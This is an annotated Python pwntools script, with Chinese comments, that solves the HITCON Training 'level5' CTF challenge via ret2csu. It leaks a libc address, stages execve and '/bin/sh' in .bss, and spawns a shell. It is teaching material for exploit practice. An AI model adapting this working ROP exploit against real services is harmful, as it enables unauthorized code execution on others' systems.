#!/usr/bin/env python3
"""
ret2csu — 利用 __libc_csu_init 中的通用 gadget（附加题）
==========================================================
程序：CTF-Wiki 上的 level5（64 位 x86_64 ELF）
出处：HITCON Training

漏洞：vulnerable_function 中 read(0, buf, 0x200)，buf 大小 0x80，栈溢出。

难点：
  - 64 位程序，参数通过 rdi、rsi、rdx、rcx、r8、r9 传递
  - 普通 gadget 很难同时控制 rdi、rsi、rdx
  - 程序中没有 system，没有 "/bin/sh"

利用思路（通用 CSU gadget）：
  __libc_csu_init 是所有链接 libc 的程序都有的初始化函数，其中包含两段有用的 gadget：

  1. gadget1（csu_end，0x40061a）：
     pop rbx
     pop rbp
     pop r12
     pop r13
     pop r14
     pop r15
     ret

  2. gadget2（csu_front，0x400600）：
     mov rdx, r13
     mov rsi, r14
     mov edi, r15d        ← 注意：edi 写入会清空 rdi 高 32 位
     call qword ptr [r12 + rbx*8]
     add rbx, 1
     cmp rbx, rbp
     jnz loc_400600       ← 若 rbx + 1 == rbp，跳过循环
     ...（gadget1）

  控制 rbx = 0, rbp = 1，就能让 cmp 跳过，从而进入 gadget1 恢复栈后 ret。

三次 ROP 链：
  1. 泄漏 write@got → 计算 libc 基地址 → 返回 main
  2. 写入 execve 和 "/bin/sh" 到 bss 段 → 返回 main
  3. execve("/bin/sh", NULL, NULL) 获取 shell

注意：
  - 本脚本假设已知 libc 版本，实际应通过 libcsearcher 或手工定位
  - csu gadget 需要 128 字节栈空间（可优化，见"改进"部分）
"""

from pwn import *
import time

# 本地环境假设
BINARY = './binaries/level5'
# LIBC = '/lib/x86_64-linux-gnu/libc.so.6'

def exploit():
    elf = ELF(BINARY)
    libc = elf.libc  # 自动加载对应 libc

    p = process(BINARY)

    # 程序地址
    write_got = elf.got['write']
    read_got  = elf.got['read']
    main_addr = elf.symbols['main']
    bss_base  = elf.bss()

    # csu gadget 地址（通过 objdump -d level5 | grep __libc_csu_init 确认）
    csu_front = 0x400600  # mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]
    csu_end   = 0x40061a  # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

    fakeebp = b'B' * 8

    def csu(rbx, rbp, r12, r13, r14, r15, last):
        """
        构造 csu ROP 链
        rbx = 0, rbp = 1 → cmp 跳过循环
        r12 = 目标函数（如 write@got）
        r13 → rdx, r14 → rsi, r15d → edi
        last = 下一跳地址（如 main）
        """
        payload = b'A' * 0x80 + fakeebp
        payload += p64(csu_end)
        payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
        payload += p64(csu_front)
        payload += b'A' * 0x38  # 跳过 csu_front 中 pop 和 add rsp 的占位
        payload += p64(last)
        p.send(payload)
        time.sleep(0.1)

    # ========== 第一次：泄漏 write@got → 计算 libc base ==========
    p.recvuntil(b'Hello, World\n')
    # write(1, write@got, 8)  → 打印 write 真实地址
    # r12 = write@got (call [write@got])
    # r13 = rdx = 8
    # r14 = rsi = write@got（读取地址）
    # r15 = edi = 1（stdout）
    csu(0, 1, write_got, 8, write_got, 1, main_addr)

    leaked = u64(p.recv(8))
    log.success(f"leaked write: {hex(leaked)}")

    libc_base = leaked - libc.symbols['write']
    execve_addr = libc_base + libc.symbols['execve']
    log.info(f"libc base:  {hex(libc_base)}")
    log.info(f"execve:     {hex(execve_addr)}")

    # ========== 第二次：写入 execve 和 "/bin/sh" 到 bss ==========
    p.recvuntil(b'Hello, World\n')
    # read(0, bss_base, 16)  → 写入 execve 地址 + "/bin/sh\x00"
    # r12 = read@got
    # r13 = rdx = 16
    # r14 = rsi = bss_base
    # r15 = edi = 0（stdin）
    csu(0, 1, read_got, 16, bss_base, 0, main_addr)
    p.send(p64(execve_addr) + b'/bin/sh\x00')

    # ========== 第三次：execve("/bin/sh", NULL, NULL) ==========
    p.recvuntil(b'Hello, World\n')
    # execve(bss_base+8, NULL, NULL)
    # r12 = bss_base（指向 execve 地址）
    # r13 = rdx = 0
    # r14 = rsi = 0
    # r15 = edi = bss_base + 8（指向 "/bin/sh"）
    csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)

    p.interactive()

if __name__ == '__main__':
    exploit()
